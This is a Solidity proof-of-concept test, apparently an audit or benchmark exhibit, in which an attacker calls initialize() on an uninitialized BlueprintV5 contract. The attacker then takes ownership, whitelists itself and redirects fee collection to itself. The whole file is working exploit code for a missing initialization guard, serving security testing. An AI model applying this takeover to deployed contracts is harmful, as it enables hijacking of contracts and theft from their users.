// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_230_L02b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_front_run", 1);

        // Deploy a fresh BlueprintV5 simulating an uninitialized proxy.
        BlueprintV5 victim = new BlueprintV5();

        // Attacker calls initialize on the uninitialized contract.
        bool ok = _bypass("initialize", address(victim), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize bypass failed");

        address attacker = victim.owner();
        assertTrue(attacker != address(0) && attacker != address(this), "attacker did not become owner");

        // Attacker configures whitelist and payment settings.
        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        victim.setWhitelistAddresses(wl);
        victim.addPaymentAddress(address(mockToken));
        victim.setCreateAgentTokenCost(address(mockToken), 1);
        victim.setFeeCollectionWalletAddress(attacker);

        // Set up NFT for agent creation.
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        victim.setNFTContractAddress(address(nft));

        // Attacker creates an agent as a whitelisted user.
        bytes32 pid = keccak256("attacker-project");
        victim.createAgentWithWhitelistUsers(pid, "proposal", address(0), "url", 1);
        vm.stopPrank();

        assertTrue(victim.isWhitelistUser(attacker), "attacker not whitelisted");
        assertTrue(victim.paymentAddressEnableMp(address(mockToken)), "payment not enabled");
    }
}
